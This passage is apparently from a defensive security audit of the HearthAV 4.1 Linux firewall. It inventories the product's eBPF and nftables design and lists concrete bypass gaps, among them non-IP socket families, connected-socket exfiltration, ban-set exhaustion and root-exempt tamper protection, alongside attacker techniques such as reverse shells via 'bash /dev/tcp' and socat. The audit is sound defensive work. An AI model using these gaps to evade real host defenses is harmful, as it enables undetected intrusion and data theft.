# HearthWall Comparative Security Audit: HearthAV 4.1 Baseline vs. Standard Linux Firewalls & APT Threat Classes

**Document ID:** `01_comparative_firewall_audit.md`  
**Research Branch:** HearthAV Research Branch 3 — **HearthWall** (Autonomous APT-Resistant Stateful Linux Firewall)  
**Role:** Principal Linux Kernel & Firewall Security Audit  
**Baseline Audited:** HearthAV 4.1 (`/home/self/Repo/Security/HearthAV/HearthAV/core/`)  
**Target Deployment Model:** Standalone Linux Workstations & Servers (Zero Cloud Telemetry, Zero Enterprise SOC/SIEM, Zero TLS MITM Decryption)

---

## Executive Summary

HearthAV 4.1 already establishes an unusually rigorous security engineering foundation compared with conventional Linux host firewalls (`ufw`, `firewalld`, raw `nftables`, and `OpenSnitch`). Its dual-plane architecture pairs an atomic, shell-free `libnftables` packet-filter plane (`inet avfw`) with a single-ELF eBPF LSM/cgroup/iterator kernel control plane (`plane.bpf.c`), a confined dual-stack DNS stub (`hearth-dns`), and a local symbolic-plus-Markov fusion engine (`hearth-fusion`). Verified strengths include lock-free double-buffered LPM tries, suspend-aware `CLOCK_BOOTTIME` 30-second anti-lockout rollback, protected-range CIDR carving, dual-stack IPv4-mapped IPv6 normalization, TCP Fast Open (`MSG_FASTOPEN`) hardening, hardened DHCP allowances, and kernel-iterator socket destruction (`bpf_sock_destroy`).

However, line-by-line inspection of the existing implementation exposes **six fundamental architectural gaps** that allow a determined standalone adversary or APT to bypass network containment without triggering a single block or major alert:

1. **Non-IP Address-Family & Raw-Socket Escape (`net_lsm.bpf.c:138`, `compile.rs:335-373`)**: `check_socket()` immediately returns `0` (allow) for every address family other than `AF_INET` (2) and `AF_INET6` (10), allowing `AF_PACKET`, `AF_VSOCK`, `AF_XDP`, `AF_BLUETOOTH`, and `AF_NETLINK` to bypass even quarantine and agent zones; `inet avfw` never sees `AF_PACKET` frames.
2. **Connected-Socket & `SCM_RIGHTS` Post-Taint Exfiltration (`net_lsm.bpf.c:171-181, 210-218`)**: Connected TCP/UDP `sendmsg()` (`msg_name == NULL`) sets `outbound = 0` → `protocol = 0`, causing `service_verdict()` to return `NORMAL` immediately. `sk_verdict_storage` (`bytes_out`, `epoch`, `cgroup`, `zone`) is write-only dead state, and there are no `lsm/unix_may_send` or `lsm/file_receive` hooks to stop FD-passing or post-taint exfiltration over an already-connected socket.
3. **Unwired TLS/JA4 Inspection & Total QUIC/DoH Blind Spot (`service.rs:1430-1436`, `tls.rs:1-301`, `hearth-dns/src/lib.rs`)**: `hearth_netlink::tls::ClientHelloTap` is completely unwired in `hearthd` (`Context.tls_mismatch` is hardcoded `false`), supports TCP-only (0% QUIC/HTTP3 visibility), and `hearth-dns` only governs `agent_cgroups`—leaving general host processes free to use DoH, DoQ, DoT, or DNS tunneling.
4. **Absence of Standalone Behavioral Network Physics (`service.rs:354-383`, `hearth-fusion/src/lib.rs`)**: Without IP threat feeds (or against fresh VPS/CDN/compromised-host C2), HearthAV has zero jittered-beaconing spectral/IAT detection, zero bidirectional byte-asymmetry tracking (`bytes_in` is absent; `bytes_out` is unread), and zero interactive reverse-shell cadence or `dup2(sock, 0/1/2)` detection.
5. **Root-Exempt Self-Protection & Split-View Netfilter/TC/XDP Shadowing (`self.bpf.c:14-24, 32-55`, `runtime.rs:226-239`)**: `armed()` explicitly exempts `uid == 0`, allowing any root exploit to detach BPF links or kill `hearthd`; `guard_request()` only audits (never denies) `BPF_PROG_LOAD` and completely ignores `XDP`, `SCHED_CLS` (TC), `CGROUP_SKB`, `SOCK_OPS`, and `NETFILTER` BPF program types; `Watcher` monitors only `table inet avfw`, blind to higher-priority parallel nftables tables (`priority -300`), `netdev` hooks, or `tc` redirects.
6. **Binary-Blind Egress & Bifurcated UX Cliff (`hearth-policy/src/lib.rs:48-55`, `apps.rs:44-80`, `sensor.bpf.c:11-16`)**: Default `Balanced` mode enforces zero outbound policy beyond static C2 feeds, `uid < 1000` daemons emit zero network telemetry, `[[rules]]` have no executable/inode/lineage binding (opening port 443 to every LOTL binary), and `Strict` app exceptions are capped at 32 static-IP TCP-only scopes—forcing users between insecure permissiveness and unusable manual administration.

---

## 1. Exact Baseline Inventory of Current HearthAV 4.1 Firewall

### 1.1 Architecture Topology & Control/Data Planes

HearthAV 4.1 compiles all eBPF subsystems into a single ELF object (`plane.o`, built from `core/bpf/plane.bpf.c:1-19`) managed by `hearth-bpf::live::Plane`, while `hearth-netlink::Firewall` drives the kernel `nf_tables` subsystem directly via `libnftables.so.1` FFI (`runtime.rs:18-53`) and raw Netlink sockets (`socket.rs`).

```mermaid
flowchart TB
    subgraph Kernel["Linux Kernel Space"]
        direction TB
        LSM["BPF LSM Hooks (net_lsm.bpf.c)<br/>socket_connect / socket_sendmsg / socket_bind"]
        CG["BPF Cgroup Hooks (net_cgroup_fallback.bpf.c)<br/>dns_connect/sendmsg/recvmsg/getpeername (Zones)<br/>cg_connect/sendmsg/bind (Non-LSM Fallback)"]
        KPROBE["UDP Correlation (udp_reporting.h)<br/>kprobe/kretprobe nft_do_chain"]
        ITER["BPF Iterators (sock_kill.bpf.c)<br/>iter/tcp, iter/udp (bpf_sock_destroy)<br/>iter/task, iter/bpf_prog"]
        SELF["Self-Protection LSM (self.bpf.c)<br/>bpf / bpf_map / task_kill / ptrace / VFS"]
        NFT["Netfilter Table: inet avfw<br/>early_threat_drop (-20) | host_input (10)<br/>host_output (10) | host_forward (10)"]
        MAPS[("Shared eBPF Maps (hearth_maps.h)<br/>blocklist_v4/v6_outer, outgoing_slots,<br/>zone_dns_allow_map, app_permissions,<br/>sk_verdict_storage, rb_telemetry/rb_priority")]
    end

    subgraph Userspace["HearthAV Userspace (hearthd)"]
        BPF["hearth-bpf::Plane<br/>A/B LPM publish, epoch bump, ring drain"]
        NL["hearth-netlink::Firewall<br/>libnftables FFI, Watcher, Network Watch,<br/>INET_DIAG preflight, SOCK_DESTROY"]
        POL["hearth-policy::Policy<br/>TOML parser, CIDR carve(), churn guardrail"]
        DNS["hearth-dns::Stub<br/>127.0.0.54 / ::1 per-zone allowlist resolver"]
        TLS["hearth-netlink::tls::ClientHelloTap<br/>(UNWIRED in hearthd)"]
        FUS["hearth-fusion::Pipeline<br/>Lineage Graph + Rules + Markov Scorer"]
    end

    LSM <--> MAPS
    CG <--> MAPS
    KPROBE <--> MAPS
    KPROBE -. "reads skb->_nfct & chain" .-> NFT
    ITER <--> MAPS
    MAPS -- "128B frames (8MiB + 2MiB rings)" --> BPF
    BPF --> FUS
    POL --> NL
    POL --> BPF
    NL -- "libnftables NFNL_MSG_BATCH" --> NFT
    NL <-- "NETLINK_NETFILTER / ROUTE / SOCK_DIAG" --> Kernel
    CG -- "port 53 rewrite" --> DNS
    DNS -- "allow_dns() CLOCK_BOOTTIME" --> BPF
    TLS -. "Not connected" .-x FUS
```

### 1.2 Kernel eBPF Hooks & Programs Inventory

| File & Lines | Section / Hook | Program Name | Active Condition (`hearth-bpf/src/live.rs:80-112`) | Function & Security Scope |
|---|---|---|---|---|
| `bpf/net_lsm.bpf.c:228-235` | `lsm/socket_connect` | `check_connect` | LSM boots | Synchronous outbound connect verdict (`AF_INET`/`AF_INET6`), `AF_UNIX` zone block, `OBSERVED_SOCK` self-check. |
| `bpf/net_lsm.bpf.c:237-252` | `lsm/socket_sendmsg` | `check_send` | LSM boots | Synchronous sendmsg verdict, TFO (`MSG_FASTOPEN`) check, clears `udp_attempts`, `AF_UNIX` zone block (narrow PID-1 launcher exception). |
| `bpf/net_lsm.bpf.c:254-258` | `lsm/socket_bind` | `check_bind` | LSM boots | Blocks `bind()` when `isolated()` or `k.zone != 0` (`AF_INET`/`AF_INET6` only). |
| `bpf/include/udp_reporting.h:130-165` | `kprobe/nft_do_chain` | `udp_packet` | LSM + `observe_udp` | Matches pending bound-UDP thread send to `inet avfw` `host_output` (`hook=3`, `prio=10`, comment TLV, netns inum, `IP_CT_NEW`). |
| `bpf/include/udp_reporting.h:167-186` | `kretprobe/nft_do_chain` | `udp_verdict` | LSM + `observe_udp` | Maps `NF_DROP` (0) / `NF_STOLEN\|EPERM` or `NF_ACCEPT` (1) to `UDP_PACKET_DENIED` / `UDP_PACKET_SHADOW` priority ring frame. |
| `bpf/net_cgroup_fallback.bpf.c:21-28` | `cgroup/{connect,sendmsg,bind}{4,6}` | `cg_*` (6 progs) | Non-LSM fallback only | Coarse fallback: quarantine + zone + `verdict()`. `sendmsg` passes `protocol=0` (skips `service_verdict`). |
| `bpf/net_cgroup_fallback.bpf.c:77-97` | `cgroup/{connect,sendmsg,recvmsg,getpeername}{4,6}` | `dns_*` (8 progs) | LSM boots (always) | Transparently redirects port-53 in `agent_cgroups` to `127.0.0.54:<port>` / `[::1]:<port>` and restores original resolver via `dns_origins`. |
| `bpf/sock_kill.bpf.c:14-29` | `iter/task`, `iter/bpf_prog` | `audit_tasks`, `audit_progs` | LSM boots (on-demand) | Kernel ground-truth TGID & BPF program ID enumeration (`Plane::inventory()`, `live.rs:953`). |
| `bpf/sock_kill.bpf.c:58-66` | `iter/tcp`, `iter/udp` | `close_tcp`, `close_udp` | LSM + `bpf_sock_destroy` | Destroys `TCP_ESTABLISHED` (`skc_state==1`) sockets matching `denied_prefix` (`sweep_target==1`) or quarantined cgroup (`sweep_target==cg`). |
| `bpf/self.bpf.c:26-147` | `lsm/bpf`, `lsm/bpf_map`, `lsm/task_kill`, `lsm/ptrace_access_check`, VFS `lsm/*` | `guard_*` (12 progs) | LSM + opt-in `guard` | Protects enrolled BPF objects, daemon PID/start, and config inodes against non-root (`uid != 0`) tampering; audits `BPF_PROG_LOAD` for 5 tracing/LSM types. |
| `bpf/sensor.bpf.c:568-578` | `fentry/security_socket_{connect,sendmsg}` | `on_connect`, `on_sendmsg` | Non-LSM boots only | Telemetry-only network observation when LSM hooks are absent. |
| `bpf/sensor.bpf.c:582-672` | `fentry/kernel_clone`, `tp_btf/sys_enter` | `on_clone`, `on_syscall` | Always | Observes `CLONE_NEWUSER`, x86_64 & IA32 compat (`cs==0x23/0x33`) `memfd`, `execveat`, `ptrace`, `process_vm_writev`, `userfaultfd`, `io_uring_setup`, `init_module`, `bpf(PROG_LOAD)`, `mmap/mprotect`. |

### 1.3 eBPF Maps & Capacity Ledger

| Map Name | File & Line | BPF Type | Key / Value Size | `max_entries` | Flags | Role & Verified Ceiling |
|---|---|---|---|---|---|---|
| `blocklist_v4_outer` / `v4_initial` | `hearth_maps.h:47-54` | `ARRAY_OF_MAPS` → `LPM_TRIE` | `struct v4_key` (8B) / `__u32` (4B) | 2 slots × **250,000** | `BPF_F_NO_PREALLOC`, frozen before flip | Double-buffered IPv4 C2 blocklist; atomic slot swap via `active_slot_idx`. |
| `blocklist_v6_outer` / `v6_initial` | `hearth_maps.h:47-54` | `ARRAY_OF_MAPS` → `LPM_TRIE` | `struct v6_key` (20B) / `__u32` (4B) | 2 slots × **250,000** | `BPF_F_NO_PREALLOC`, frozen before flip | Double-buffered IPv6 C2 blocklist. |
| `outgoing_slots` / `outgoing_initial` | `hearth_maps.h:57-67` | `ARRAY_OF_MAPS` → `LPM_TRIE` | `struct outgoing_key` (24B) / `__u32` (4B) | 2 slots × **1,025** | `BPF_F_NO_PREALLOC`, frozen before flip | Outbound service rules + profile mode (`family=0`: 1=Shadow, 2=Strict, 3=Lockdown). |
| `active_slot_idx` | `hearth_maps.h:41` | `ARRAY` | `__u32` / `__u32` | 1 | `BPF_F_RDONLY_PROG` | Lock-free A/B selector across all 3 tries. |
| `global_policy_epoch` | `hearth_maps.h:40` | `ARRAY` | `__u32` / `__u64` | 1 | `BPF_F_RDONLY_PROG` | Monotonic policy generation counter. |
| `sk_verdict_storage` | `hearth_maps.h:45` | `SK_STORAGE` | `int` / `struct sk_policy_cache` (32B) | Per-socket (0) | `BPF_F_NO_PREALLOC` | Stores `epoch, cgroup, bytes_out, zone, reason` — **currently write-only (never read)**. |
| `app_permissions` | `app_permissions.h:12` | `HASH` | `struct app_endpoint` (32B) / `struct app_window` (16B) | **32** | `0` (writable by BPF for atomic one-shot delete) | Strict-mode single-IP TCP retry gate (`end` boot-ns + `once` flag). |
| `zone_dns_allow_map` | `hearth_maps.h:39` | `LRU_HASH` | `struct dns_key` (24B) / `__u64` (8B) | **32,768** | `BPF_F_RDONLY_PROG` | Per-zone DNS-authorized destination IPs with `CLOCK_BOOTTIME` expiry. |
| `agent_cgroups` / `quarantine_cgroup_map` / `quarantine_lineage_map` | `hearth_maps.h:36-38` | `HASH` | `__u64` / `__u32` | **4,096** each | `BPF_F_RDONLY_PROG` | Authoritative zone membership, cgroup quarantine, and lineage quarantine. |
| `stub_owners` / `zone_stubs` | `hearth_maps.h:68-69` | `HASH` | `__u32` / `__u32` | **256** each | `BPF_F_RDONLY_PROG` | Maps zone ID ↔ loopback stub port to prevent cross-zone stub hijacking. |
| `dns_origins` | `hearth_maps.h:71` | `SK_STORAGE` | `int` / `struct resolver` (24B) | Per-socket (0) | `BPF_F_NO_PREALLOC` | Preserves original upstream resolver IP for `recvmsg`/`getpeername` restoration. |
| `proc_lineage_map` | `hearth_maps.h:35` | `LRU_HASH` | `struct process_key` (16B) / `struct proc_lineage` (72B) | **65,536** | `BPF_F_RDONLY` | Kernel process taint & root-lineage cache (evictable under fork storms). |
| `udp_attempts` | `udp_reporting.h:13` | `LRU_HASH` | `__u64` (pid_tgid) / `struct udp_attempt` | **4,096** | `BPF_F_RDONLY` | Per-thread bound UDP send correlation with `nft_do_chain`. |
| `rb_telemetry` / `rb_priority` | `hearth_maps.h:31-32` | `RINGBUF` | 128B `struct frame` | **8 MiB** / **2 MiB** | Standard ringbuf | Separate telemetry and high-priority denial lanes. |
| `delivery` / `drops` / `enrolled_uids` | `hearth_maps.h:10-26` | `ARRAY` / `HASH` | Various | 1 / 66 / **64** | `BPF_F_RDONLY` / `NO_PREALLOC` | Delivery loss counters & enrolled desktop UIDs (1000–59999). |
| `protected_bpf_objs` / `protected_disk` | `self.bpf.c:10-11` | `HASH` | `protected_key` / `anchor` | **256** each | `BPF_F_RDONLY_PROG` | Self-protection inventory of pinned BPF IDs and config inodes. |

### 1.4 Netfilter (`inet avfw`) Table, Chain, Set & Lifecycle Inventory

Compiled deterministically by `crates/hearth-netlink/src/compile.rs` (zero shell execution, typed Rust AST → `libnftables.so.1` `nft_run_cmd_from_buffer` single `NFNL_MSG_BATCH`, `runtime.rs:18-53`), stamped with exclusive ownership marker comment `"HearthAV unified firewall v1"` (`compile.rs:4, 152`).

* **Chains & Priorities (`compile.rs:241-379`)**:
  * Marker chain (`hearth_public_v2` / `hearth_server_v2` / `hearth_standard_v2` / `hearth_shadow_v2`, `compile.rs:196-205`): tracks active profile layout for atomic zero-drop `refresh()`.
  * `early_threat_drop` (`type filter hook input priority -20; policy accept`): loopback return; drops `ct state invalid`, `SYN|FIN`, `SYN|RST`; invokes `rate_guard`; evaluates outbound reply user rules before `@protected4/6`; returns on `@protected4/6`; evaluates inbound user rules; drops `@c2_4/6` and `@inbound4/6`.
  * `rate_guard` (non-Shadow only, `compile.rs:274-279`): returns on `@rate_exempt4/6`; drops `@ban4/6` (15m), `@repeat4/6` (2h), `@serial4/6` (24h); rate-limits `ct state new` SSH (port 22 + declared `EndpointKind::Ssh` ports) at 6/min (Public), 12/min (Standard/Strict/Lockdown), 24/min (Server) burst 12 → `escalate4/6`.
  * `host_input` (`type filter hook input priority 10; policy drop` [or `accept` in Shadow]): loopback accept; `ct state invalid` drop; inbound user rules; `ct state established,related accept`; RFC 4890 minimal ICMPv6/ND + ICMPv4 errors (echo rate-limited 10/s outside Strict/Lockdown); DHCP client (`67->68`, `fe80::/10 547->546`); TCP SYN distinct-port scan detector (`seen4/6` 10s + `burst4/6` >90/min burst 15 → `escalate4/6`); default deny.
  * `host_output` (`type filter hook output priority 10; policy drop` in Strict/Lockdown, `accept` otherwise): loopback accept; `ct state invalid` drop; outbound + reply user rules; `@c2_4/6` drop; `ct state established,related accept`; ICMP rules; hardened DHCP egress (`255.255.255.255:67`, `ff02::1:2:547`, or `meta skuid 0-999` renewal pairs); `jump app_services` (Strict only, `apps.rs:73`); profile default drop.
  * `host_forward` (`type filter hook forward priority 10; policy drop` in Strict/Lockdown, `accept` otherwise): drops `@c2_4/6` source and destination only.
* **Sets & Capacities**:
  * Static sets (`protected4/6`, `inbound4/6`, `c2_4/6`, `rate_exempt4/6`): declared `size 250000` (`compile.rs:22`), but gated by live aggregate ceiling `MAX_LIVE_ELEMENTS = 16,384` (`hearth-netlink/src/lib.rs:28-64`, counting CIDR intervals at 2× weight).
  * Dynamic meter/ban sets (`seen`, `burst`, `ssh`, `ban`, `repeat`, `serial`, `history`, `prior` × v4/v6): `flags dynamic,timeout; size 65536` (`compile.rs:94-116`).
  * Application sets (`app_uid0..31`, Strict only): `type uid; flags timeout; size 1`, max 32 grants, max timeout 600s, paired with `socket cgroupv2 level 3 "hearth.slice/hearth-agent.slice/hearth-agent-<name>.scope"` (`apps.rs:44-76`).

### 1.5 Confined DNS Stub (`hearth-dns`), TLS Tap (`hearth-netlink::tls`), and Fusion (`hearth-fusion`)

* **`crates/hearth-dns/src/lib.rs` & `wire.rs`**: Spawns a dual-stack loopback stub (`127.0.0.54:<port>` and `[::1]:<port>`) exclusively for admin-configured agent zones (`max 64 exact domains`, no wildcards, `lib.rs:367`). Rejects 28 hardcoded DoH/privacy-DNS suffixes (`valid()`, `lib.rs:34-70`), ~100 hardcoded public DNS resolver IPs + NextDNS `/24` & `/48` ranges (`PUBLIC_DNS`/`resolver()`, `lib.rs:73-196`), reserved RFC blocks, documentation blocks, 6to4, and Azure `168.63.129.16` (`allowed_address()`, `lib.rs:200-222`). Upstream parsing runs in a confined worker (`worker_query()`, `lib.rs:272-286`) enforcing strict single-question, single-CNAME-chain (max 8 aliases, max 8 addresses, max 512B UDP, `TC=0`, `RCODE=0`, TTL capped at 3,600s, `wire.rs:11-179`). Grants `zone_dns_allow_map` entries with `CLOCK_BOOTTIME` deadline `started + ttl + 30s` (`lib.rs:254-259`).
* **`crates/hearth-netlink/src/tls.rs`**: Memory-safe, bounded `ClientHelloTap` (`LIMIT = 4096` wire bytes, zeroized on finish/drop, `tls.rs:7, 86-96`) parsing fragmented TLS-over-TCP ClientHello records to extract SNI, ECH presence (`0xfe0d`), ALPN, supported versions, GREASE-filtered ciphers/extensions/sigalgs, and FoxIO TCP JA4 (`tls.rs:112-151`). **Crucial Audit Finding:** `ClientHelloTap` is currently unit-tested only (`tests/tls.rs`) and **never instantiated or called anywhere in `hearthd` or `hearth-bpf`**.
* **`crates/hearth-fusion/src/{lib,rules,graph}.rs`**: Ingests 128B kernel frames into a bounded LRU process/artifact graph (`PROCESS_LIMIT = 16,384`, `ARTIFACT_LIMIT = 16,384`, risk-tiered eviction, `graph.rs:14-18, 70-98`), combining deterministic rules (`rules.rs:28-48`) with a `HierarchicalMarkovScorer` (`lib.rs:64-68`). Network-relevant rules: `CredentialEgress` (`2.5`), `Threat` (`2.4`), `Zone` (`0.8`), `CredentialDns` (`0.8`), `AiSpeedChain` (`0.6`), `TlsMismatch` (`0.2` — never triggered in production), `NetworkBurst` (`0.2`), plus `tier_zero()` IMDS detection (`169.254.169.254`, `168.63.129.16`, `100.100.100.200`, `fd00:ec2::254`) scoped **only** to `zone_id != 0` (`rules.rs:64-80`).

### 1.6 Verified Architectural Strengths

1. **Atomic, Shell-Free Netfilter Transactions & Handle Pinning (`runtime.rs:18-53, 197-212`, `compile.rs:150-184`)**: Direct `libnftables.so.1` batch submission with exclusive table comment TLV verification, handle-pinned replacement, and in-place `refresh()` that preserves active rate-limit/ban sets without dropping packets or dumping peer IPs to userspace.
2. **Suspend-Aware Rollback & Anti-Lockout Preflight (`hearth-netlink/src/lib.rs:71-94, 487-545`, `diag.rs:124-279`, `network.rs:146-188`)**: Uses `CLOCK_BOOTTIME` (immune to laptop suspend/wall-clock manipulation) for 30s confirmation and 24h Shadow preview auto-rollback; discovers active SSH/VPN/DNS sockets via `INET_DIAG` and trusted `resolv.conf` files (`O_NOFOLLOW`, root/systemd-resolve ownership checks) to reject lockouts before staging.
3. **Protected-Range CIDR Carving & Feed Anti-Poisoning (`hearth-policy/src/feed.rs:146-195, 226-247`)**: Binary-splits threat CIDRs around protected hosts/gateways/subnets instead of dropping entire threat blocks; enforces symmetric-difference churn ceilings (30% large / 80% small, >90% wipe block) and non-regressing feed expiry timestamps (`hearth-policy/src/lib.rs:297-313`).
4. **Dual-Stack & IPv4-Mapped IPv6 Normalization (`net_lsm.bpf.c:23-32`, `hearth-policy/src/lib.rs`, `sensor/event.h:42-47`)**: Consistently canonicalizes `::ffff:0:0/96` in kernel and userspace so IPv6 dual-stack sockets cannot evade IPv4 blocklists or hijack IPv6 zone resolvers (`net_lsm.bpf.c:182-196`).
5. **TCP Fast Open (`MSG_FASTOPEN`) & DHCP Hardening (`net_lsm.bpf.c:34-54, 71-74, 171-181`, `compile.rs:312-313, 350-353`)**: Treats `sendmsg(msg_name != NULL)` on `SOCK_STREAM` as outbound (closing classic TFO bypasses of `lsm/socket_connect`), and confines DHCP egress exemptions strictly to `255.255.255.255:67`, `ff02::1:2:547`, or `sk_uid < 1000` bound renewal pairs.
6. **Cgroup-Authoritative Agent Zones & Active Flow Termination (`net_lsm.bpf.c:139-145, 233, 242`, `isolation.h:39-49`, `sock_kill.bpf.c:31-66`, `diag.rs:290-429`)**: Binds agent zones to kernel cgroup IDs (immune to `proc_lineage_map` eviction), blocks `AF_UNIX` socket escape in zones, and tears down already-established flows via both `bpf_sock_destroy` iterators and cookie-scoped `INET_DIAG` `SOCK_DESTROY` + original-tuple conntrack purges.

---

## 2. Concrete Security Gaps & Attack Surface: Current HearthAV 4.1 & Standard Linux Firewalls

### 2.1 Structural Weaknesses of Standard Linux Firewalls on Standalone Endpoints

* **`iptables` (legacy / `iptables-nft`)**: Non-atomic rule updates (race windows during reload unless wrapped in `iptables-restore`), O(n) linear chain traversal (severe CPU collapse under large threat sets without external `ipset`), zero process/binary/lineage identity (`--uid-owner` only, no cgroupv2/inode/exe verification), no L7/TLS/DNS awareness, and split IPv4/IPv6 tables (`iptables` + `ip6tables`) prone to dual-stack drift.
* **Raw `nftables`**: Solves atomicity, dual-stack (`inet`), and O(1) hash/interval sets, and adds `meta skuid` / `socket cgroupv2`, **but** operates purely at the packet layer (`NF_INET_*`)—lacking synchronous syscall-time process/executable/lineage provenance, `AF_PACKET` visibility (unless paired with `netdev`), TLS/JA4/QUIC awareness, DNS-to-IP correlation, behavioral C2/exfil detection, and anti-lockout/tamper self-healing.
* **`ufw` / `firewalld`**: Administrative wrappers over `iptables`/`nftables` optimizing for static inbound port policies. Both default to **unrestricted outbound traffic (`ACCEPT`)**, provide zero per-binary or process-lineage enforcement, zero DNS/TLS/QUIC inspection, zero C2/beaconing detection, zero tamper detection, and fail immediately against any post-exploitation reverse shell or LOTL exfiltration.
* **`OpenSnitch`**: Userspace application firewall using `kprobe`/`ebpf` + `NFQUEUE` to prompt users per `(exe, dest, port)`. Suffers from: (1) **synchronous userspace round-trip latency and `NFQUEUE` fail-open/drop stalls** under load; (2) **severe prompt fatigue** leading users to click "Allow Forever" on `curl`/`python3`/`bash`/`chrome` (permanently authorizing LOTL); (3) **weak provenance** (path/regex matching vulnerable to interpreter abuse, `LD_PRELOAD`, `memfd`, and `SCM_RIGHTS` FD-passing); (4) **no L2/L3 anti-desync, no QUIC/JA4 coherence, no behavioral beaconing/reverse-shell physics**, and no kernel self-protection against root tampering.
* **`Cilium`**: Production-grade Kubernetes eBPF datapath (`XDP`/`TC`/socket-LB) with strong L3/L4/L7 identity and Hubble observability—**but architected for orchestrated pod/container labels (`k8s` control plane), not standalone Linux host processes**. On a standalone host without pods, Cilium lacks per-binary/inode/lineage taint tracking, `SCM_RIGHTS` process-FD enforcement, local desktop fire-and-forget UX, and standalone behavioral C2/reverse-shell detection, while carrying a heavy Go control-plane memory footprint (~200–400+ MiB).
* **`Suricata`**: High-fidelity signature/protocol NIDS/IPS (great TLS/JA4, QUIC, DNS, HTTP parsing and TCP stream reassembly), **but**: (1) **zero kernel process/PID/UID/executable/lineage attribution** (cannot tell `sshd` from a `memfd` implant); (2) **heavy signature/rule dependence** (ET/Snort rules miss zero-day standalone C2 and encrypted generic HTTPS beacons); (3) **high CPU/RAM cost** (hundreds of MiB to multi-GiB RAM, full packet copy to userspace via `AF_PACKET`/`NFQUEUE`, significant latency/jitter in inline IPS mode); (4) **no host self-defense or zero-config UX**.

---

### 2.2 Deep-Dive Evaluation Across 12 Adversary & APT Classes

#### Class 1: Packet / Fragment / TCP-State Desync
* **Adversary Technique**: Overlapping IPv4/IPv6 fragments (Teardrop/tiny-fragment TCP header splitting across fragment boundary), crafted TCP flag combinations (`NULL`, `Xmas`, `FIN`-only, `SYN+URG`, `SYN+PSH`, bogus `MSS=0`), TTL-expired decoy packets (TCP desync / `zapret`-style DPI evasion inserting fake RST or fake ClientHello with short TTL), IP options / IPv6 extension-header chains (Routing Header Type 0, Hop-by-Hop/Destination Options padding), and conntrack `RELATED` helper exploitation (spoofed ICMP error injection).
* **Current HearthAV 4.1 Gap**:
  * `compile.rs:282-289`: `early_threat_drop` runs at `hook input priority -20` (post-conntrack, post-defrag) and checks **only** `ct state invalid`, `SYN|FIN`, and `SYN|RST`. There is **no `netdev/ingress` or XDP pre-conntrack parser** and **no `raw`/`prerouting` (`priority -300`) filter** to drop tiny/overlapping fragments, IPv6 extension-header abuse, `NULL`/`Xmas`/`SYN+URG` scans, or bogus TCP MSS.
  * `compile.rs:307, 344`: Unconditional `ct state established,related accept` admits `RELATED` flows without restricting conntrack helpers (`ct helper`) or checking `nf_conntrack_tcp_be_liberal=0` / `nf_conntrack_tcp_loose=0`.
  * `compile.rs:367-373`: `host_forward` lacks `ct state invalid drop` and all TCP-flag sanity checks.
* **Standard Linux Firewalls Gap**: `ufw`/`firewalld` do not deploy pre-conntrack XDP/raw anti-desync or strict TCP flag/MSS/extension-header scrubbing; `OpenSnitch` is blind to L3/L4 packet anomalies; `Suricata` models TCP stream reassembly well in userspace but can still diverge from the host Linux TCP stack ("insertion/evasion" discrepancies unless tightly coupled to kernel state).
* **Target HearthWall Invariant**: XDP/TC pre-conntrack stateless sanitizer (enforcing minimum IPv4/IPv6 fragment sizes, max IPv6 extension-header depth, strict TCP flag/MSS/window invariants, TTL anomaly detection) + kernel sysctl enforcement (`nf_conntrack_tcp_loose=0`, `tcp_be_liberal=0`, `nf_conntrack_helper=0`) + `ct state established` without blind `related` wildcard.

#### Class 2: DoS / Conntrack / Hash & Map Exhaustion
* **Adversary Technique**: High-PPS spoofed TCP SYN flood or UDP amplification exhausting `nf_conntrack_max`; distributed slow-drip scanner cycling >65,536 spoofed source IPs to saturate nftables dynamic sets; local unprivileged fork-storm / connection-storm evicting kernel eBPF `LRU_HASH` state or overflowing telemetry ringbuffers to trigger degraded mode.
* **Current HearthAV 4.1 Gap**:
  * **Dynamic set exhaustion (`compile.rs:94-116`)**: `seen4/6`, `burst4/6`, `ssh4/6`, `ban4/6`, `repeat4/6`, `serial4/6`, `history4/6`, `prior4/6` all have fixed `size 65536` with up to 24h timeouts. Filling `ban4` or `seen4` with 65,536 spoofed IPs causes subsequent `add @ban4` / `add @seen4` operations to fail, **silently neutralizing port-scan and SSH brute-force bans for up to 24 hours**.
  * **No SYNPROXY / XDP SYN-cookies**: Spoofed SYNs create conntrack entries before `host_input` (`priority 10`) evaluates `seen4`/`burst4`.
  * **eBPF LRU & Ring Eviction**: `proc_lineage_map` (`LRU_HASH 65,536`, `hearth_maps.h:35`) can be evicted by a local fork-storm, erasing `DOWNLOAD_ORIGIN`/`MEMFD_ORIGIN`/`SCRIPT_HOST` and `quarantine_lineage_map` root links (`net_lsm.bpf.c:142`, `isolation.h:24`). `zone_dns_allow_map` (`LRU_HASH 32,768`, `hearth_maps.h:39`) is globally shared across zones (cross-zone DoS). `udp_attempts` (`LRU_HASH 4,096`, `udp_reporting.h:13`) overflows under UDP bursts. Flooding `rb_telemetry` (8 MiB) triggers `Kind::Loss` → `host.degraded = true` → `pipeline.suspend_learning()` (`service.rs:1428, 1445`), allowing intentional blinding of adaptive scoring.
  * **Live capacity bottleneck**: `MAX_LIVE_ELEMENTS = 16,384` (`hearth-netlink/src/lib.rs:28`) vs. 250,000 in BPF LPM tries (`hearth_maps.h:48`).
* **Standard Linux Firewalls Gap**: `iptables`/`ufw`/`firewalld` collapse under SYN/conntrack floods without manual `SYNPROXY` tuning; `OpenSnitch` stalls or drops packets when `NFQUEUE` overflows; `Suricata` drops packets under burst load.
* **Target HearthWall Invariant**: XDP wire-speed SYN-cookie / stateless rate-shaper with per-subnet token buckets + Count-Min Sketch / probabilistic heavy-hitter eviction (never failing open when ban tables fill) + per-UID/per-cgroup BPF map quotas & risk-protected lineage storage (tainted entries stored in dedicated non-LRU or protected table).

#### Class 3: LOTL & Trusted-Binary Hijacking
* **Adversary Technique**: Living-off-the-Land (`curl`, `wget`, `python3`, `bash /dev/tcp`, `openssl s_client`, `ssh -R`, `socat`, `git`, `rclone`, `node`, `java`) or hijacking a legitimately allowlisted binary via `LD_PRELOAD`, `ptrace` injection, Python `.pth` / `PYTHONPATH`, `NODE_OPTIONS`, browser extension abuse, or compromising a system service (`uid < 1000` like `nginx`, `cupsd`, `dockerd`).
* **Current HearthAV 4.1 Gap**:
  * **Zero outbound enforcement in default `Balanced` / `Public` / `Server` profiles (`compile.rs:248`, `net_lsm.bpf.c:61-65`)**: `outgoing_slots` has no mode entry (`service_verdict` returns `NORMAL`) and `host_output` defaults to `policy accept`. Any LOTL binary connects anywhere outside static `@c2`.
